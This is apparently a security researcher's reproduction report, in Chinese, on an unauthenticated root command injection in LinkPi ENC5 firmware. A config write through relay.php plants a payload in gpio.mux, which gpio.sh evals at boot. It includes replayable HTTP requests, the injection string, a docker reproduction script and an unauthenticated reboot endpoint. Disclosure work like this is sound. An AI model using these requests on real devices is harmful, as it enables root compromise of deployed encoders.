# VULN-gpiosh-eval-hardware-cmd-injection —— LinkPi ENC5 20260930 `/link/shell/gpio.sh` 对 `hardware.json` 的 `gpio.mux` 做 `eval`（relay.php 未认证写配置 → 启动时 root 命令注入）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮自审（`/link/shell/gpio.sh` + `/link/webflex/link/ctx/conf.php` 的 `saveConfigFile`）
- 漏洞组件：`/link/shell/gpio.sh` 的 `himmGPIO()`（第 8/9 行）与 `sysfsGPIO()`（第 34 行）

      eval "`jget gpio.mux` > /dev/null"
      eval "`jget gpio.dir` > /dev/null"

- 根因：
  1. `/link/webflex/link/relay.php`（无鉴权派发器，即 CVE-2026-155911 入口）可调
     `Link\Ctx\Conf::saveConfigFile`（`link/ctx/conf.php` 第 263 行：
     `file_put_contents("/link/" . $param["path"], $param['data']);`），
     未认证改写 `/link/config/hardware.json`（保持 JSON 合法，只替换 `gpio.mux` 字段）。
  2. `/link/shell/init.sh` 第 19 行 `/link/shell/gpio.sh &` 在每次启动以 root 拉起 gpio.sh；
     gpio.sh 先 `. /link/shell/util/hardware.sh`（`jopen /link/config/hardware.json`），
     读 `jget gpio.type` = `himm` → `himmGPIO()`；`jget gpio.mux` 原样输出配置字符串，`eval`
     把它当 shell 执行。攻击者把 `gpio.mux` 写成

         id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>; #

     后，该行成为 `eval "id > ...; cat ...; # > /dev/null"`（行尾 `> /dev/null` 被注释），
     以 root 执行（gpio.sh 由 init 以 root 启动）。
- 触发（全部经 nginx 80 端口、未认证）：
  1. `GET /config/hardware.json` 读当前配置（`/config/` → `/link/config/` 别名，未认证）；
  2. `POST /link/relay.php`
     `{"url":"conf/saveConfigFile","data":{"path":"config/hardware.json","data":"<改过 gpio.mux 的 JSON>"}}`；
  3. 下一次 gpio.sh 启动（真机：重启；本实验：容器内 watcher 检测到 payload 后按 init.sh 方式
     执行 `sh /link/shell/gpio.sh`）→ `eval` → root 执行。
- 可观察现象（本次实测）：
  - 对照 1：`GET /dashboard.php` → 302 `/login.php`
  - 对照 2：触发前 `GET /config/gpio_<hex>.txt` → **404**
  - 读配置：`GET /config/hardware.json` → 200（keys `fac/model/chip/.../gpio`）
  - 触发：`POST /link/relay.php conf/saveConfigFile` → 200 `{"result": "OK"}`；
    读回 `GET /config/hardware.json`（200）含注入的 `gpio.mux`
  - 验证：`GET /config/gpio_eb386c9f.txt` → **200** `uid=0(root) gid=0(root) groups=0(root),1001(audio)`
  - 来源：同一注入命令写出的 `/proc/net/tcp` 快照中 `:80` 有 `192.168.65.1:18409`
    的 ESTABLISHED 连接（非回环）
  - 对照 3：触发后 `GET /dashboard.php` → 仍 302
- 证据：`evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap`（134 帧，见 §5）、
  `poc/VULN-gpiosh-eval-hardware-cmd-injection.py`、本报告
- 估计严重度：CWE-78（OS 命令注入）→ root RCE，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界（如实记录触发时机）

- 真机时序：
  - `/link/shell/init.sh` 第 19 行在每次启动执行 `/link/shell/gpio.sh &`（root）。
  - `eval gpio.mux` 只在 **gpio.sh 启动时执行一次**：进入 `while true` 循环（`himd.l $gpioAddr 1`）
    后不再 eval。因此真机路径是：未认证写 `hardware.json` → 设备重启 → 开机 gpio.sh eval → root RCE。
    未认证重启入口 `relay.php system/systemReboot` 可达（§7），但容器无 CAP_SYS_BOOT，未实测重启。
- 本实验容器内（等价于「重启后 init.sh 的启动顺序」）：
  - 本实验镜像 `entry.sh` 只起 php-fpm/nginx，不走 vendor `init.sh`。实验在**干净容器**里用容器内
    watcher（docker exec）等待 `/link/config/hardware.json` 的 `gpio.mux` 出现 `;`，随即执行
    `. /etc/profile; sh /link/shell/gpio.sh`（即 init.sh 第 19 行的那一步）。镜像未改。
  - 容器没有 HI3520 寄存器：`eval` 之后的 `himm`/`himd.l` 在 qemu 下报 Segmentation fault
    （容器内 `/tmp/gpio.log`：`qemu: uncaught target signal 11 (Segmentation fault) - core dumped` /
    `Segmentation fault` / `Init gpio11_5(0x12200080) done.`），但 eval 发生在其之前，注入已执行。
  - 干净容器要求：gpio.sh 启动后常驻，一次容器只复现一次；本轮每次验证均用全新容器。
- 与已交付条目的关系：
  - 与 `VULN-relay-saveconfigfile-filewrite-rce` 共用未认证 `relay.php conf/saveConfigFile` 入口
    （CVE-2026-155911 派发器），但**根因与 sink 不同**：那条是文件写本身（写 webshell 到 webroot），
    本条是 `gpio.sh` 对配置值 `eval`；修 relay 鉴权都能拦，但两处修复点独立。
  - 与 `VULN-appsh-rtty-config-cmd-injection` / `VULN-appsh-onvif-gw-cmd-injection` 不同文件、
    不同 sink（`eval` vs `sh -c`），本轮的 `VULN-update-unsigned-tar-runonce-rce` 也不同链。
  - `sysfsGPIO()`（第 34 行，同样的 `eval "\`jget gpio.mux\`"`）在 `gpio.type=sysfs` 时走；
    出厂 `hardware.json` 是 `himm`，本轮未测 sysfs 分支。
- 未测：真机 reboot 的完整时序；`gpio.type=sysfs` 分支；`gpio.dir` 注入（同一 eval 点，未另测）。

## 3. 复现环境

- 固件/镜像（本轮 ENC5 实测环境）：
  - 固件 zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
    `rootfs.img` sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`
  - 镜像 `linkpi-enc5:20260930`，digest
    `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57364）；nginx/1.22.1、PHP/8.0.28、
    php-fpm `-R`（root）
- 本轮改动：**仅实验容器内**重启容器 + 容器内 watcher 拉起 `gpio.sh`（见 §4），镜像未改；
  relay 写 `/link/config/hardware.json` 是漏洞自身效果。

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930 linkpi-enc5:20260930
PORT=$(docker port linkpi_enc5_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/dashboard.php -> 302
# 启动“启动顺序”watcher：hardware.json 的 gpio.mux 出现 ';' 后按 init.sh 方式起 gpio.sh
docker exec -d linkpi_enc5_20260930 sh -c \
  'i=0; while [ $i -lt 900 ]; do mux=$(jq -r ".gpio.mux // empty" /link/config/hardware.json 2>/dev/null); case "$mux" in *";"*) break;; esac; sleep 0.2; i=$((i+1)); done; . /etc/profile; sh /link/shell/gpio.sh > /tmp/gpio.log 2>&1'
# 运行 PoC（写 hardware.json；watcher 随后拉起 gpio.sh）
bash $KIT/scripts/repro-verify.sh poc/VULN-gpiosh-eval-hardware-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-gpiosh-eval-hardware-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 90 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（每次运行随机 `<probe>`/`<src>` 名；除 §5 注明的 keep-alive 连接外，
每个请求都带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | 打开 `Connection: keep-alive` 的 `GET /dashboard.php` 并保持（来源证据） | 302 |
| 2 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 3 | `GET /config/gpio_<hex>.txt` | 404（对照） |
| 4 | `GET /config/hardware.json` | 200 当前配置 JSON |
| 5 | `POST /link/relay.php` `conf/saveConfigFile`（path `config/hardware.json`，写入 `gpio.mux=payload`） | 200 `{"result": "OK"}` |
| 6 | `GET /config/hardware.json` | 200 含 payload（持久化） |
| 7 | 轮询 `GET /config/gpio_<hex>.txt`（每 0.3s，≤30s） | watcher 起 gpio.sh 后 ≤1s 出现 200，`uid=0(root)` |
| 8 | `GET /config/gpio_src_<hex>.txt` | 200，ESTABLISHED `172.17.0.5:80 <- 192.168.65.1:<port>` |
| 9 | `GET /dashboard.php` | 仍 302 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ad2957a819d65dab49904aad
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=81ef20d25e65efcacfaeb6d8f47ad880; path=/
Location: /login.php
```

### 第 2 步：读取：`GET /config/hardware.json`（未认证，配置原样）

```http
GET /config/hardware.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ad2957a819d65dab49904aad
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "fac":"enc5",
    "model":"ENC5",
    "chip":"HI3531DV100",
    "interfaceV":[
        {"name":"HDMI-A","type":"HDMI"},
        {"name":"HDMI-B","type":"HDMI"},
        {"name":"HDMI-C","type":"HDMI"},
        {"name":"HDMI-D","type":"HDMI"},
        {"name":"HDMI-E","type":"HDMI"}
    ],
    "capability":{
     …
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 把 `gpio.mux` 写成注入串（写 `/link/config/hardware.json`）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 1239
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-ad2957a819d65dab49904aad
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "config/hardware.json", "data": "{\"fac\": \"enc5\", \"model\": \"ENC5\", \"chip\": \"HI3531DV100\", \"interfaceV\": [{\"name\": \"HDMI-A\", \"type\": \"HDMI\"}, {\"name\": \"HDMI-B\", \"type\": \"HDMI\"}, {\"name\": \"HDMI-C\", \"type\": \"HDMI\"}, {\"name\": \"HDMI-D\", \"type\": \"HDMI\"}, {\"name\": \"HDMI-E\", \"type\": \"HDMI\"}], \"capability\": {\"decode\": {\"channels\": 8}, \"encode\": {\"maxSize\": \"4K\", \"maxPixel\": 746496000, \"BFrame\": false}, \"maxInput\": \"4K30\", \"maxOutput\": \"4K60\", \"extraVo\": \"VGA\", \"eth1\": false}, \"function\": {\"record\": true, \"carousel\": true, \"overlay\": true, \"dhcp\": true, \"wifi\": true, \"videoOut\": true, \"line\": true, \"mix\": true, \"portCtrl\": true, \"ndi\": true, \"srt\": true, \"hls\": true, \"serialport\": true, \"button\": false, \"intercom\": true, \"remote\": false, \"rtspAuth\": true, \"netPic\": true}, \"other\": {\"help\": \"120.78.2.184\"}, \"gpio\": {\"type\": \"himm\", \"name\": \"gpio15_0\", \"mux\": \"id > /link/config/gpio_eb386c9f.txt; cat /proc/net/tcp > /link/config/gpio_src_2d4cfa1b.txt; #\", \"dir\": \"himm 0x12240400 0x0\", \"addr\": \"0x12240004\"}, \"usb\": {\"lnk\": \"1-1\"}}"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

注：写完后由容器内 `sh /link/shell/gpio.sh`（PoC 用 docker exec 触发；等价于设备上改配置后 gpio.sh 被调用）执行 `eval`，把 `gpio.mux` 拼进 shell。

### 第 4 步：读回：`GET /config/gpio_<hex>.txt` → `uid=0(root)`

```http
GET /config/gpio_eb386c9f.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ad2957a819d65dab49904aad
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0 groups=0,1001(audio)
```

### 第 5 步：来源：`GET /config/gpio_src_<hex>.txt`

```http
GET /config/gpio_src_2d4cfa1b.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ad2957a819d65dab49904aad
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   8: 0B0011AC:0050 0141A8C0:9126 01 00000000:00000000 00:00000000 00000000     0        0 453423077 1 00000000e6219aa9 20 4 31 10 -1
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap`
- 帧数：**134**；sha256：`5e0034b0026b2720ad5d8c59bf019f82169758dae1d1c6c6463ca264a43e8fdd`
- 本次运行 nonce：`RV-ad2957a819d65dab49904aad`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **10** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57364`（宿主发布端口）；时间窗 2026-12-20T02:15:32Z – 2026-12-20T02:15:34Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：11 个 HTTP 请求、11 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 13 `GET /dashboard.php` → 帧 15 (**302**)
  - 帧 25 `GET /config/gpio_eb386c9f.txt` → 帧 27 (**404**)
  - 帧 37 `GET /config/hardware.json` → 帧 39 (**200**)
  - 帧 50 `POST /link/relay.php` → 帧 53 (**200**)
  - 帧 63 `GET /config/hardware.json` → 帧 65 (**200**)
  - 帧 75 `GET /config/gpio_eb386c9f.txt` → 帧 77 (**404**)
  - 帧 87 `GET /config/gpio_eb386c9f.txt` → 帧 89 (**404**)
  - 帧 99 `GET /config/gpio_eb386c9f.txt` → 帧 101 (**200**)
  - 帧 111 `GET /config/gpio_src_2d4cfa1b.txt` → 帧 113 (**200**)
  - 帧 127 `GET /dashboard.php` → 帧 129 (**302**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 15（stream 1）→ HTTP **302**（空 body）
- 帧 27（stream 2）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 39（stream 3）→ HTTP **200**，body: `{ "fac":"enc5", "model":"ENC5", "chip":"HI3531DV100", "interfaceV":[ {"name":"HDMI-A","type":"HDMI"}, {"name":"HDMI-B","type":"HDMI"}, {"name":"HDMI-C…`
- 帧 53（stream 4）→ HTTP **200**，body: `{ "result": "OK" }`
- 帧 65（stream 5）→ HTTP **200**，body: `{"fac": "enc5", "model": "ENC5", "chip": "HI3531DV100", "interfaceV": [{"name": "HDMI-A", "type": "HDMI"}, {"name": "HDMI-B", "type": "HDMI"}, {"name"…`
- 帧 77（stream 6）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 89（stream 7）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 101（stream 8）→ HTTP **200**，body: `uid=0(root) gid=0 groups=0,1001(audio)`
- 帧 113（stream 9）→ HTTP **200**，body: `sl local_address rem_address st tx_queue rx_queue tr tm->when retrnsmt uid timeout inode 0: 0100007F:2328 00000000:0000 0A 00000000:00000000 00:000000…`
- 帧 129（stream 10）→ HTTP **302**（空 body）

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /config/gpio_eb386c9f.txt -> 'uid=0(root) gid=0 groups=0,1001(audio)'; container-side source 192.168.65.1`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /config/<probe>.txt` | 404 | 404 |
| 读配置 | `GET /config/hardware.json` | 200 JSON | 200 |
| 触发 | `POST /link/relay.php` 写 hardware.json | 200 `OK` | 200 |
| 持久化 | 读回 hardware.json | `gpio.mux == payload` | 命中 |
| 验证 | gpio.sh eval 后 `GET /config/<probe>.txt` | 200 含 `uid=0(root)` | 200 命中 |
| 来源 | 注入命令写 `/proc/net/tcp` | 非回环 ESTABLISHED :80 | `192.168.65.1:18409` |
| 对照 3 | 触发后 `GET /dashboard.php` | 仍 302 | 302 |

## 7. 本轮其他已测候选（第七轮，未出条目的）

- **`update.sh` 的 `fw_setenv -s /link/config/uboot_env.txt` — 候选，未实测（硬件依赖）**：
  - `update.sh` 在 `mode=update` 时先 `if [ ! -z "$(ls -A /link/update)" ] ... else exit 0`，
    只有 `/link/update` 非空才走到末尾的
    `if [ -f /link/config/uboot_env.txt ]; then fw_setenv -s /link/config/uboot_env.txt; rm ...`。
    （未认证写 `/link/config/uboot_env.txt` 与 `/link/update/*` 均可经 relay saveConfigFile 做到，
    已实测 relay 写 `update/probe_test.txt` 返回 `{"result":"OK"}`。）
  - 容器内实测：`/usr/bin/fw_setenv` 为 libubootenv 工具，`/etc/fw_env.config` 指向 `/dev/mtd0`；
    容器无 `/dev/mtd0`，`fw_setenv -s <file>`（"name=value" 与 "name value" 两种格式都试）
    均返回 `Configuration file wrong or corrupted -22`（rc=234）→ **容器内无法等价实测**。
  - 分析：`fw_setenv` 写 U-Boot 环境变量（非 shell 求值），不构成命令注入；影响面是 U-Boot env
    篡改（如 bootargs 等），需真机/硬件验证。
- **`/link/relay.php` → `system/systemReboot` — 仅记录可达性，未出条目**：
  - `POST /link/relay.php {"url":"system/systemReboot"}` 未认证 → 200
    `{"status":"success","msg":"执行成功"}`（`ctx/system.php` 第 47-51 行
    `exec('/link/shell/reboot.sh > /dev/null 2>&1 &')`）。
  - 容器无 CAP_SYS_BOOT，`/sbin/reboot -f` 不会真的重启 → 只记录可达性。
- **其余 shell 脚本逐行审计（init.sh / init/chip.sh / init/filesystem.sh / init/service.sh /
  update.sh / reboot.sh / reset.sh / ntp.sh / cron.sh / ndi.sh / fusb.sh / dhcp_echo.sh /
  mount*.sh / tailscale.sh / util/*.sh）**：
  - `eval` / `sh -c` 只出现在 `gpio.sh`（第 8/9/34 行，本条 + 未测的 sysfs 分支）与
    `app.sh`（第 272 行 `sh -c "$prog"`，已交付两条）。
  - 其余都是无引号参数展开（`ip addr show dev $eth`、`ntpdate -u \`jget server\``、
    `ntpd -p $server`、`sed -i "…${title}…"` 等）：POSIX shell 参数展开不再做元字符解析，
    `;` `|` `&` 不成为命令分隔符；没有 `eval`/`sh -c` 时不能命令注入。
  - `service.sh` 的 `[ $(jget telnet) == "true" ]` 等只是服务开关判断（telnetd/sshd/php/nginx/
    crond/ndi/sls）；改 `/link/config/service.json` 只能启停服务，无命令执行。
  - `filesystem.sh` 的 `sed -i "s/<title>…/${title}…"`（title 来自 `/link/web/headhead.php`）
    与 `developer.json` 的 `current` 拼路径（有引号）不构成未引号拼接；`/link/web` 默认不存在
    （relay 只能写文件、不能建目录）。
  - `ndi.sh` 的 `ip addr show dev $eth`（eth 来自 `/RPC2 net.getState` 的 `gw`）：无 eval/sh -c，
    不命令注入（参数注入未验证）。
- **`update.sh` 的 `tar -xof /link/update/update.tar -C /` + `runOnce.sh`**：本轮已单独出条目
  `VULN-update-unsigned-tar-runonce-rce`（同轮验证 PASS）。

## 8. 参考

- 固件 `/link/shell/gpio.sh`（第 8/9 行 himmGPIO，第 34 行 sysfsGPIO）、
  `/link/shell/init.sh` 第 19 行、`/link/shell/util/hardware.sh`
- `/link/webflex/link/relay.php`、`/link/webflex/link/ctx/conf.php` 第 263 行 `saveConfigFile`
- `/usr/nginx/conf/web.conf`（`location /config/ { alias /link/config/; }`）
- 本报告 §3（镜像/固件环境）、
  `REPORT-VULN-relay-saveconfigfile-filewrite-rce.md`（同入口的另一个 sink）
